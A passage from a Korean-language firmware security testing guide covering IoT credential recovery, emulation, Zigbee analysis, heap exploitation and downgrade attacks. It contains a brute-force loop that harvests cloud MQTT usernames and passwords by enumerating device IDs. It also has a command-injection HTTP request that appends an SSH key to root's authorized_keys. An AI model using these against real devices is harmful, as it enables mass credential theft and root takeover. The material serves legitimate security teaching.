STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) 클라우드 구성 및 MQTT 자격 증명 수집

- URL을 구성하고 curl로 JSON을 가져온 다음 jq로 파싱해 비밀 정보를 추출합니다.

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) 평문 MQTT와 취약한 토픽 ACL 악용(있는 경우)

- 복구한 자격 증명을 사용해 유지 관리 토픽을 구독하고 민감한 이벤트를 찾으세요:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) 예측 가능한 기기 ID 열거(승인된 경우 대규모로 수행)

- 많은 생태계에서 제조업체 OUI/제품/유형 바이트 뒤에 순차 접미사를 붙입니다.
- 후보 ID를 순회하며 토큰을 생성하고 구성 정보를 프로그래밍 방식으로 가져올 수 있습니다:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

참고
- 대량 열거를 시도하기 전에 항상 명시적인 승인을 받으세요.
- 가능하면 대상 하드웨어를 수정하지 않고 비밀을 복구할 수 있도록 에뮬레이션이나 정적 분석을 우선하세요.


펌웨어를 에뮬레이션하면 기기의 작동 방식이나 개별 프로그램에 대해 **동적 분석**을 수행할 수 있습니다. 이 방식은 하드웨어 또는 아키텍처 종속성 때문에 문제가 생길 수 있지만, 라즈베리 파이처럼 아키텍처와 엔디언이 일치하는 기기나 미리 빌드된 가상 머신으로 루트 파일 시스템이나 특정 바이너리를 옮기면 추가 테스트를 진행하는 데 도움이 됩니다.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>개별 바이너리 에뮬레이션

단일 프로그램을 검사할 때는 프로그램의 엔디언과 CPU 아키텍처를 파악하는 것이 중요합니다.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>MIPS 아키텍처 예시

MIPS 아키텍처 바이너리를 에뮬레이션하려면 다음 명령을 사용할 수 있습니다:

```bash
file ./squashfs-root/bin/busybox
```

필요한 에뮬레이션 도구를 설치하려면 다음 명령을 사용합니다:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

MIPS(빅 엔디언)에는 `qemu-mips`를 사용하고, 리틀 엔디언 바이너리에는 `qemu-mipsel`을 사용합니다.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>ARM 아키텍처 에뮬레이션

ARM 바이너리도 비슷한 방식으로 처리하며, 에뮬레이션에는 `qemu-arm` 에뮬레이터를 사용합니다.

### <span class="translation-source-anchor" id="full-system-emulation"></span>전체 시스템 에뮬레이션

[Firmadyne](https://github.com/firmadyne/firmadyne), [Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) 등의 도구는 전체 펌웨어 에뮬레이션을 지원하며, 프로세스를 자동화하고 동적 분석을 돕습니다.

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>에뮬레이션을 위한 분할 및 검증된 루트 파일 시스템 재구성

SquashFS 슈퍼블록을 읽을 수 있지만 inode, 디렉터리 또는 프래그먼트 테이블 오프셋이 올바르지 않다면, 곧바로 `unsquashfs`를 패치하지 마세요. 초기 부팅 바이너리를 역분석하고 해당 바이너리가 구성하는 블록 장치 그래프를 재현하세요. 임베디드 시스템은 명목상 루트 파티션을 노출하면서도 다른 파티션에서 가져온 섹터를 덧붙이는 `dm-linear` 매핑으로 실제 파일 시스템을 구성할 수 있습니다. 슈퍼블록만 검사하면 이후의 모든 메타데이터 블록이 어긋나 있어도 검사를 통과할 수 있습니다.<sup>[[11]](#references)</sup>

펌웨어의 산술 연산을 정확히 보존하세요. 특히 길이가 바이트, 512바이트 섹터 또는 4KiB 페이지 중 무엇을 나타내는지 확인하고, 시프트와 절삭을 원래 순서 그대로 재현하며, A/B 레이아웃에서 뱅크에 따라 달라지는 후미 영역도 고려하세요. 예를 들어, `(partition_bytes >> 12) << 3` 먼저 4KiB 경계에 맞춰 절삭한 다음 결과를 512바이트 섹터 단위로 표현합니다. 이를 `partition_bytes // 512`로 대체하면 추가된 영역이 몇 킬로바이트 이동해 이후의 모든 SquashFS 테이블이 손상될 수 있습니다.<sup>[[11]](#references)</sup>

유용한 검증 절차는 다음과 같습니다.<sup>[[11]](#references)</sup>

1. 검증기/init 바이너리에서 각 `dm-linear` 세그먼트의 원본 장치, 시작 섹터, 길이를 복구합니다.
2. 정렬 의미를 변경하지 않은 채 영역을 연결하거나 매핑합니다.
3. 추출이 여전히 실패하면 예측된 경계 주변의 좁은 범위만 검색하고, 그럴듯한 슈퍼블록 하나만으로 판단하지 말고 연속된 여러 메타데이터 구조가 유효한지 확인합니다.
4. 재구성한 이미지에 수정되지 않은 `unsquashfs`를 실행합니다. 모든 디렉터리와 조각을 성공적으로 탐색하는 것이 `unsquashfs -stat`보다 더 강력한 증거입니다.

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>분석가가 제어하는 dm-verity 대체

분석가가 QEMU 커널, initramfs, 가상 디스크를 제어하는 경우, 공급업체의 검증용 PID 1을 작고 정적으로 링크된 init으로 대체해 수정된 루트를 부팅할 수 있습니다. 이는 **실험실 부팅 체인의 대체**이지, dm-verity나 RSA 서명, Secure Boot 또는 TPM 봉인 키를 깨는 것이 아닙니다.<sup>[[11]](#references)</sup>

대체 init은 원래 부팅 경로의 실제 동작 부분을 따라야 합니다. `devtmpfs`를 마운트하고, `setsid()`를 호출하고, 파일 디스크립터 0–2를 `/dev/console`에 연결하고, `/proc`과 `/sys`를 마운트한 다음, 제공된 블록 장치를 기다리고, 수정된 루트를 읽기 전용으로 마운트하고, 기존 루트의 의사 파일 시스템을 분리하고, 새 마운트를 `/`에 옮긴 다음 `chroot`하고, 펌웨어의 원래 `/sbin/init`을 `execve()`로 실행합니다. `MS_MOVE`를 수행하기 **전에** `/dev`, `/proc`, `/sys`를 분리하면 새 루트에 속한 마운트 지점을 실수로 분리하는 일을 방지할 수 있습니다.<sup>[[11]](#references)</sup>

변경 가능한 장치 상태는 수정된 불변 루트와 분리해 두세요. qcow2 오버레이는 원본 디스크의 LVM 상태를 보존하고, 두 번째 읽기 전용 virtio 디스크는 수정된 SquashFS를 제공할 수 있습니다.<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>오프라인 이미지 상태 디버깅

부팅이 느리거나, 시작 스크립트가 데이터를 삭제하거나, 콘솔 로그가 불안정해 오류가 가려지는 경우 게스트 외부에서 영구 상태를 검사합니다. 실행 중인 VM이 사용 중인 오버레이는 절대로 연결하지 마세요. `qemu-nbd`로 노출하고, LVM 검색 범위를 의도한 NBD 파티션으로 제한한 뒤, 연결을 해제하기 전에 볼륨 그룹을 비활성화하세요.<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

반복 가능한 오류 격리를 위해 안정적인 쓰기 가능 볼륨에 타임스탬프가 포함된 마커 파일을 기록하고 오프라인에서 확인하세요. `/dev/kmsg`, FIFO, 일시적인 콘솔은 속도 제한이나 프로세스의 조기 종료 때문에 오탐을 일으킬 수 있습니다. 또한 관련 없는 코드를 변경하기 전에 계층 간 인터페이스가 정확히 일치하는지 비교하세요. `uname -r`과 `/lib/modules/`, 디스크의 ext4 기능과 커널 구성, 그리고 Mesa `libGL` 버전과 DRI 드라이버 ABI 및 PCI에서 파생된 드라이버 이름을 비교합니다. 구성 요소가 존재하고 `dlopen()`에 성공하더라도, 이를 사용하는 쪽이 다른 ABI를 기대하면 사용할 수 없을 수 있습니다.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="dynamic-analysis-in-practice"></span>실전 동적 분석

이 단계에서는 실제 장치 환경이나 에뮬레이션된 장치 환경을 분석에 사용합니다. 운영 체제와 파일 시스템에 대한 셸 접근을 유지하는 것이 필수입니다. 에뮬레이션은 하드웨어와의 상호작용을 완벽하게 모사하지 못할 수 있으므로, 간혹 에뮬레이션을 다시 시작해야 합니다. 파일 시스템을 다시 살펴보고, 노출된 웹페이지와 네트워크 서비스를 악용하며, 부트로더 취약점을 조사해야 합니다. 펌웨어 무결성 테스트는 잠재적인 백도어 취약점을 식별하는 데 매우 중요합니다.

## <span class="translation-source-anchor" id="runtime-analysis-techniques"></span>런타임 분석 기법

런타임 분석은 프로세스나 바이너리가 실행되는 환경에서 상호작용하는 작업으로, gdb-multiarch, Frida, Ghidra 같은 도구를 사용해 중단점을 설정하고 퍼징 등의 기법으로 취약점을 식별합니다.

임베디드 대상에 완전한 디버거가 없다면, 장치에 정적으로 링크된 `gdbserver`를 **복사**하고 원격으로 연결합니다.<sup>[[6]](#references)</sup>

```bash
# On device
gdbserver :1234 /usr/bin/targetd
```

```bash
# On host
gdb-multiarch /path/to/targetd
target remote <device-ip>:1234
```

### <span class="translation-source-anchor" id="zigbee--radio-co-processor-message-mapping"></span>Zigbee / 무선 코프로세서 메시지 매핑

IoT 허브에서는 RF 스택이 **무선 MCU**와 Linux 사용자 공간 프로세스 사이에 분할되는 경우가 많습니다. 다음 경로를 매핑하는 것이 유용합니다.<sup>[[8]](#references)</sup>

1. 공중을 통해 전송되는 **RF 프레임**
2. 무선 MCU의 **컨트롤러 측 파서**
3. Linux로 전달되는 **시리얼/UART 텍스트 또는 TLV 프로토콜** (예: `/dev/tty*`)
4. 메인 데몬의 **애플리케이션 디스패처**
5. **프로토콜별 핸들러 / 상태 머신**

이 아키텍처에서는 리버싱 대상이 하나가 아니라 두 개가 됩니다. 컨트롤러가 바이너리 무선 프레임을 `Group,Command,arg1,arg2,...` 같은 텍스트 프로토콜로 변환한다면 다음을 파악해야 합니다.

- **메시지 그룹**과 디스패치 테이블
- 어떤 메시지가 **네트워크**에서 올 수 있고 어떤 메시지가 컨트롤러 자체에서 오는지
- 정확한 **제조업체별 판별 필드** (예: Zigbee `manufacturer_code` 및 사용자 지정 `cluster_command`)
- 어떤 핸들러가 **커미셔닝**, 검색 또는 펌웨어/모델 다운로드 단계에서만 접근 가능한지

Zigbee의 경우 페어링 트래픽을 캡처하고 대상이 여전히 기본 **링크 키** `ZigBeeAlliance09`에 의존하는지 확인합니다. 그렇다면 커미셔닝 트래픽을 스니핑해 **네트워크 키**를 알아낼 수 있습니다. Zigbee 3.0 설치 코드는 이러한 노출을 줄이므로, 테스트한 장치가 실제로 이를 강제하는지 기록합니다.

### <span class="translation-source-anchor" id="manufacturer-specific-protocol-handlers-and-fsm-gated-reachability"></span>제조업체별 프로토콜 핸들러와 FSM으로 제한되는 접근성

공급업체별 Zigbee/ZCL 명령은 표준 클러스터보다 더 나은 공략 대상인 경우가 많습니다. 검증이 충분히 시험되지 않은 **사용자 지정 파싱 코드**와 내부 **FSM**으로 이어지기 때문입니다.<sup>[[8]](#references)</sup>

실무 워크플로:

- 명령 디스패처를 역분석해 **공급업체 전용 핸들러**를 찾습니다.
- **FSM 상태**, **이벤트**, **검사**, **동작**, **다음 상태** 테이블을 파악합니다.
- 자동으로 다음 단계로 진행되는 **전이 상태**와 공격자가 제어하는 상태를 결국 재설정하거나 해제하는 재시도/오류 분기를 파악하세요.
- 버그가 있는 핸들러에 항상 도달할 수 있다고 가정하지 말고, 데몬을 취약한 상태로 만들려면 어떤 정상적인 프로토콜 교환이 필요한지 확인하세요.

타이밍에 민감한 프로토콜에서는 Python 프레임워크를 통한 패킷 재생이 너무 느릴 수 있습니다. 더 신뢰할 수 있는 방법은 벤더급 스택을 사용해 실제 하드웨어(예: **nRF52840**)에서 정상 장치를 에뮬레이션하여 올바른 **엔드포인트**, **속성**, 커미셔닝 타이밍을 구현하는 것입니다.

### <span class="translation-source-anchor" id="fragmented-download-bug-class-in-embedded-daemons"></span>임베디드 데몬의 분할 다운로드 버그 유형

임베디드 데몬에서는 다음과 같은 **분할된 blob/모델/구성 다운로드**에서 반복적으로 버그가 발생합니다:<sup>[[8]](#references)</sup>

1. **첫 번째 조각** (`offset == 0`)은 `ctx->total_size`을 저장하고 `malloc(total_size)`을 할당합니다.
2. 이후 조각에서는 `packet_total_size >= offset + chunk_len`와 같은 공격자가 제어하는 **패킷 내** 필드만 검증합니다.
3. 복사 작업은 `memcpy(&ctx->buffer[offset], chunk, chunk_len)`을 사용하면서 **원래 할당된 크기**와 비교해 확인하지 않습니다.

이를 통해 공격자는 다음을 전송할 수 있습니다.

- 작은 힙 할당을 유도하기 위해 선언된 총 크기가 **작은** 첫 번째 유효 조각.
- **예상 오프셋**은 맞지만 `chunk_len`은 더 큰 후속 조각.
- 새로운 검사를 통과하면서도 원래 할당된 버퍼를 오버플로하는 위조된 패킷 내 크기.

취약한 경로가 커미셔닝 로직 뒤에 있는 경우, 잘못된 조각을 보내기 전에 대상이 예상된 모델 다운로드 또는 blob 다운로드 상태에 들어가도록 유도할 만큼 충분한 **장치 에뮬레이션**을 익스플로잇에 포함해야 합니다.

### <span class="translation-source-anchor" id="protocol-driven-free-triggers"></span>프로토콜을 통한 `free()` 트리거

임베디드 데몬에서 힙 메타데이터 익스플로잇을 트리거하는 가장 쉬운 방법은 흔히 "정리 작업을 기다리는 것"이 아니라 **프로토콜 자체의 오류 처리를 강제로 유도하는 것**입니다:<sup>[[8]](#references)</sup>

- 잘못된 후속 조각을 보내 FSM이 **재시도** 또는 **오류** 상태로 진입하도록 합니다.
- 재시도 횟수 제한을 초과시켜 데몬이 **컨텍스트를 재설정**하고 손상된 버퍼를 해제하게 합니다.
- 예측 가능한 이 `free()`를 이용해 프로세스가 관련 없는 이유로 충돌하기 전에 할당자 측 프리미티브를 트리거합니다.

이는 임베디드 Linux의 **musl/uClibc/dlmalloc 계열** 할당자를 공격할 때 특히 유용합니다. 청크 메타데이터를 손상시키면 unlink/unbin 로직을 쓰기 프리미티브로 바꿀 수 있습니다. 안정적인 패턴은 실제 빈 포인터를 곧바로 덮어써 프로세스를 충돌시키는 대신, **크기 필드**를 손상시켜 할당자 순회가 **오버플로된 버퍼 안에 배치한 가짜 청크**를 향하게 하는 것입니다.

## <span class="translation-source-anchor" id="binary-exploitation-and-proof-of-concept"></span>바이너리 익스플로잇 및 개념 증명

확인된 취약점의 PoC를 개발하려면 대상 아키텍처에 대한 깊은 이해와 저수준 언어 프로그래밍 능력이 필요합니다. 임베디드 시스템에서는 바이너리 런타임 보호 기법이 드물지만, 적용된 경우 Return Oriented Programming(ROP)과 같은 기법이 필요할 수 있습니다.

### <span class="translation-source-anchor" id="uclibc-fastbin-exploitation-notes-embedded-linux"></span>uClibc fastbin 익스플로잇 참고 사항(임베디드 Linux)

- **Fastbin과 병합:** uClibc는 glibc와 유사한 fastbin을 사용합니다. 이후 큰 할당이 `__malloc_consolidate()`를 트리거할 수 있으므로, 가짜 청크는 검사 조건(올바른 크기, `fd = 0`, 주변 청크가 "사용 중"으로 인식됨)을 통과해야 합니다.<sup>[[6]](#references)</sup>
- **ASLR이 적용된 비-PIE 바이너리:** ASLR이 활성화되어 있어도 메인 바이너리가 **비-PIE**이면 바이너리 내부의 `.data/.bss` 주소는 고정됩니다. 이미 유효한 힙 청크 헤더와 비슷한 영역을 대상으로 지정하면 fastbin 할당을 **함수 포인터 테이블**에 배치할 수 있습니다.
- **파서를 멈추는 NUL:** JSON을 파싱할 때 페이로드의 `\x00`은 파싱을 중단시키면서 스택 피벗/ROP 체인에 사용할 공격자 제어 후행 바이트를 남겨둘 수 있습니다.
- **`/proc/self/mem`을 통한 셸코드:** `open("/proc/self/mem")`, `lseek()`, `write()`를 호출하는 ROP 체인을 사용하면 알려진 메모리 매핑에 실행 가능한 셸코드를 심고 그곳으로 점프할 수 있습니다.

## <span class="translation-source-anchor" id="prepared-operating-systems-for-firmware-analysis"></span>펌웨어 분석을 위한 사전 구성 운영 체제

[AttifyOS](https://github.com/adi0x90/attifyos) 및 [EmbedOS](https://github.com/scriptingxss/EmbedOS) 같은 운영 체제는 필요한 도구를 갖춘 사전 구성 환경을 제공하여 펌웨어 보안 테스트를 지원합니다.

## <span class="translation-source-anchor" id="prepared-oss-to-analyze-firmware"></span>펌웨어 분석용 사전 구성 OS

- [**AttifyOS**](https://github.com/adi0x90/attifyos): AttifyOS는 사물 인터넷(IoT) 기기의 보안 평가 및 침투 테스트를 지원하도록 설계된 배포판입니다. 필요한 도구가 모두 설치된 사전 구성 환경을 제공하므로 시간을 크게 절약할 수 있습니다.
- [**EmbedOS**](https://github.com/scriptingxss/EmbedOS): 펌웨어 보안 테스트 도구가 미리 탑재된 Ubuntu 18.04 기반 임베디드 보안 테스트 운영 체제입니다.

## <span class="translation-source-anchor" id="firmware-downgrade-attacks--insecure-update-mechanisms"></span>펌웨어 다운그레이드 공격 및 안전하지 않은 업데이트 메커니즘

공급업체가 펌웨어 이미지에 대한 암호화 서명 검증을 구현하더라도 **버전 롤백(다운그레이드) 방지는 종종 빠져 있습니다**. 부트 로더나 복구 로더가 내장된 공개 키로 서명만 검증하고 플래시할 이미지의 *버전* (또는 단조 증가 카운터)을 비교하지 않으면, 공격자는 유효한 서명이 여전히 있는 **더 오래되고 취약한 펌웨어**를 정상적으로 설치해 패치된 취약점을 다시 노출시킬 수 있습니다.<sup>[[4]](#references)</sup>

일반적인 공격 절차:

1. **이전 버전의 서명된 이미지 확보**
   * 공급업체의 공개 다운로드 포털, CDN 또는 지원 사이트에서 가져옵니다.
   * 관련 모바일/데스크톱 애플리케이션에서 추출합니다(예: Android APK의 `assets/firmware/` 내부).
   * VirusTotal, 인터넷 아카이브, 포럼 등의 타사 저장소에서 가져옵니다.
2. 노출된 업데이트 채널을 통해 이미지를 기기에 **업로드하거나 제공합니다** :
   * 웹 UI, 모바일 앱 API, USB, TFTP, MQTT 등.
   * 많은 소비자용 IoT 기기는 Base64로 인코딩된 펌웨어 블롭을 받아 서버 측에서 디코딩한 뒤 복구/업그레이드를 시작하는 *인증되지 않은* HTTP(S) 엔드포인트를 노출합니다.
3. 다운그레이드한 뒤에는 최신 릴리스에서 패치된 취약점을 악용합니다(예: 나중에 추가된 명령 삽입 필터의 취약점).
4. 선택적으로 지속성을 확보한 뒤 탐지를 피하기 위해 최신 이미지를 다시 플래시하거나 업데이트를 비활성화합니다.

### <span class="translation-source-anchor" id="example-command-injection-after-downgrade"></span>예: 다운그레이드 후 명령 삽입

```http
POST /check_image_and_trigger_recovery?md5=1; echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC...' >> /root/.ssh/authorized_keys HTTP/1.1
Host: 192.168.0.1
Content-Type: application/octet-stream
Content-Length: 0
```

취약한(다운그레이드된) 펌웨어에서는 `md5` 매개변수가 입력값을 정화하지 않은 채 셸 명령에 직접 연결되므로 임의의 명령을 삽입할 수 있습니다(여기서는 SSH 키 기반 루트 액세스를 활성화합니다). 이후 펌웨어 버전에는 기본 문자 필터가 도입되었지만, 다운그레이드 방지 기능이 없어 수정 사항은 무용지물이 됩니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="extracting-firmware-from-mobile-apps"></span>모바일 앱에서 펌웨어 추출하기

많은 공급업체는 앱이 블루투스/Wi-Fi를 통해 기기를 업데이트할 수 있도록 전체 펌웨어 이미지를 함께 제공하는 모바일 앱에 포함합니다. 이러한 패키지는 일반적으로 `assets/fw/` 또는 `res/raw/`와 같은 경로의 APK/APEX 안에 암호화되지 않은 상태로 저장됩니다. `apktool`, `ghidra`, 또는 간단한 `unzip` 같은 도구를 사용하면 실제 하드웨어를 건드리지 않고도 서명된 이미지를 추출할 수 있습니다.<sup>[[4]](#references)</sup>

```
$ apktool d vendor-app.apk -o vendor-app
$ ls vendor-app/assets/firmware
firmware_v1.3.11.490_signed.bin
```

### <span class="translation-source-anchor" id="updater-only-anti-rollback-bypass-in-ab-slot-designs"></span>A/B 슬롯 설계에서 업데이터만 우회하는 롤백 방지 기능

일부 공급업체는 다운그레이드 방지 **래칫**을 구현하지만, *업데이터* 로직 내부에만 구현합니다(예: CAN을 통한 UDS 루틴, 복구 명령 또는 사용자 공간 OTA 에이전트). 이후 **부트로더**가 이미지 서명/CRC만 확인하고 파티션 테이블이나 슬롯 메타데이터를 신뢰한다면, 롤백 방지 기능은 여전히 우회될 수 있습니다.<sup>[[7]](#references)</sup>

일반적인 취약 설계:

- 펌웨어 메타데이터에는 버전 설명자와 **보안 래칫** /단조 증가 카운터가 모두 포함됩니다.
- 업데이터는 이미지의 래칫을 영구 저장소에 저장된 값과 비교하고, 더 오래된 서명 이미지를 거부합니다.
- 부트로더는 해당 래칫을 **파싱하지 않고** , 선택된 슬롯을 부팅하기 전에 헤더, CRC 및 서명만 검증합니다.
- 슬롯 활성화 정보는 파티션 테이블이나 슬롯별 세대 카운터에 별도로 저장되며, 검증된 정확한 펌웨어 다이제스트에 **암호학적으로 결합되어 있지 않습니다** .

이로 인해 듀얼 슬롯 시스템에서 **이미지 하나를 검증하고 다른 이미지를 부팅하는** 원시 동작이 가능합니다. 공격자가 최신 서명 이미지를 사용해 업데이터가 슬롯 B를 다음 부팅 대상으로 지정하게 한 뒤 재부팅 전에 슬롯 B를 덮어쓸 수 있다면, 부트로더는 이미 확정된 슬롯 메타데이터만 신뢰하므로 다운그레이드된 이미지를 부팅할 수 있습니다.

흔한 악용 패턴:

1. **최신 서명** 펌웨어를 비활성 슬롯에 업로드하고 일반 검증/전환 루틴을 실행해 해당 슬롯이 다음 활성 슬롯으로 지정되도록 합니다.
2. **아직 재부팅하지 마세요**. 같은 세션에서 슬롯 준비/삭제 루틴에 다시 진입합니다.
3. 오래된 부팅 상태 또는 슬롯 선택 로직을 악용해 업데이터가 방금 활성화한 **동일한 물리 슬롯**을 삭제하도록 합니다.
4. 해당 슬롯에 **더 오래되었지만 여전히 서명된** 펌웨어를 기록합니다.
5. 래칫을 적용하는 검증 루틴을 건너뛰고 곧바로 재부팅합니다.
6. 부트로더는 활성화된 슬롯을 선택하고 서명/무결성만 확인한 뒤 이전 이미지를 부팅합니다.

A/B 업데이트 구현을 역공학할 때 살펴볼 사항:

- 성공적으로 전환한 뒤에도 갱신되지 않는 **부팅 시 플래그**에서 슬롯 선택을 도출하는지 확인합니다.
- 오래된 상태를 기준으로 슬롯을 지우고 **현재 커밋된 레이아웃**은 고려하지 않는 `prepare_passive_slot()` 스타일의 루틴.
- 검증된 이미지 해시를 저장하지 않고 **세대 카운터** / 활성 플래그만 증가시키는 `part_write_layout()` 스타일의 함수.
- 사용자 공간이나 업데이트 프로그램 코드에서 롤백 방지 검사를 구현했지만 ROM / 부트로더 / 보안 부팅 단계에는 **구현하지** 않음.
- 콘텐츠가 제거된 후 다시 기록되었는데도 슬롯을 부팅 가능한 상태로 표시해 두는 삭제 또는 복구 루틴.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>업데이트 로직 평가 체크리스트

* *업데이트 엔드포인트*의 전송 및 인증이 적절히 보호되고 있나요(TLS + 인증)?
* 플래싱 전에 기기가 **버전 번호** 또는 **단조 증가 롤백 방지 카운터**를 비교하나요?
* 보안 부팅 체인 내에서 이미지가 검증되나요(예: ROM 코드에서 서명을 확인)?
* 부트로더가 서명/CRC만 확인하는 대신 업데이트 프로그램과 **동일한 롤백 방지 규칙을 적용하나요** ?
* 슬롯 활성화 메타데이터가 **검증된 펌웨어 다이제스트/버전에 연결**되어 있나요, 아니면 승격 후 슬롯을 수정할 수 있나요?
* 슬롯 전환이 성공한 후 기기가 강제로 재부팅되나요, 아니면 동일한 세션에서 이후 업데이트/삭제 루틴에 계속 접근할 수 있나요?
* 사용자 영역 코드가 추가적인 유효성 검사를 수행하나요(예: 허용된 파티션 맵, 모델 번호)?
* *부분* 또는 *백업* 업데이트 흐름에서도 동일한 검증 로직을 재사용하나요?

> 💡  위 항목 중 하나라도 누락되었다면 플랫폼은 롤백 공격에 취약할 가능성이 높습니다.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>실습용 취약 펌웨어

펌웨어 취약점 발견을 연습하려면 다음 취약 펌웨어 프로젝트를 시작점으로 사용하세요.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Damn Vulnerable Router Firmware Project
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- 매우 취약한 ARM 라우터 (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Azeria Labs 가상 머신 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- 심각하게 취약한 IoT 장치(DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>취약한 IoT 이미지와 수정된 쌍둥이 이미지를 비교하세요

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)는 이미지마다 하나의 기기 프로필과 하나의 취약점이 포함된 합성 Yocto `qemuarm64` 이미지를 제공하며, 비교할 수 있도록 수정된 쌍둥이 이미지도 제공합니다.<sup>[[16]](#references)</sup> 이 이미지들은 실습용이며, **제조업체 펌웨어가 아닙니다**: 일부 무선 통신 기반 사례는 무선을 에뮬레이션하는 대신 MQTT 또는 TCP를 통해 애플리케이션 프레임을 전달합니다.<sup>[[17]](#references)</sup> 격리된 일회용 환경에서만 실행하고, 포트 포워딩을 통해 연결된 포트를 신뢰할 수 없는 네트워크에 노출하지 마세요.<sup>[[16]](#references)</sup>

익스플로잇을 회귀 테스트하려면 이미지 하나와 그 `-fixed` 쌍을 빌드하고, **한 번에 하나씩** 부팅한 다음, 각 이미지에 동일한 입력을 전송합니다.<sup>[[17]](#references)[[18]](#references)</sup> 수정된 쌍은 장치와 서비스를 유지하면서 대상 취약점만 제거합니다.<sup>[[18]](#references)</sup> `--only-fixed`는 수정된 이미지만 선택하고, `--firmware`는 빌드를 정확한 ID로 제한합니다.<sup>[[19]](#references)</sup> Docker Compose는 Yocto 이미지를 빌드합니다. 호스트에서 부팅하려면 QEMU와 `zstd`가 필요하며, Linux Docker 호스트에서는 `scripts/run-qemu-docker.sh`를 사용할 수 있습니다.<sup>[[16]](#references)</sup>

예를 들어, 벤치마크 저장소 루트에서 스마트 플러그의 MQTT 유지보수 [명령 삽입](../../pentesting-web/command-injection.md) 사례를 비교해 보세요.<sup>[[17]](#references)</sup> 한 터미널에서 취약한 이미지를 부팅하고, 다른 터미널에서 클라이언트를 실행합니다. 수정된 이미지를 부팅하기 전에 QEMU를 중지하고 동일한 클라이언트 요청을 반복합니다.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> 클라이언트는 호스트로 포워딩된 MQTT 포트 `1883`를 사용합니다. 취약한 응답에는 `uid=0(root)`가 포함되지만, 수정된 이미지는 삽입된 `id`를 실행하지 않아야 합니다.<sup>[[17]](#references)[[18]](#references)</sup> 이는 정적인 발견 결과만이 아니라 익스플로잇 신호를 테스트합니다.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

다른 이미지 ID와 프로토콜별 테스트 클라이언트는 벤치마크의 장치 페이로드 가이드를 참조하세요. 합성 PLC 사례에서는 게스트의 Modbus/TCP `502` 포트를 호스트의 `1502` 포트로 포워딩합니다. [Modbus](../../network-services-pentesting/pentesting-modbus.md) 및 [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) 페이지에서 기반 프로토콜을 다룹니다.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>임베디드 KMS/Vault 상태에서 펌웨어 복호화 키 복구하기

업데이트 이미지에 작은 평문 메타데이터와 큰 고엔트로피 블롭이 섞여 있다면, 무차별 대입을 시도하기 전에 컨테이너를 먼저 분석하세요:<sup>[[1]](#references)</sup>

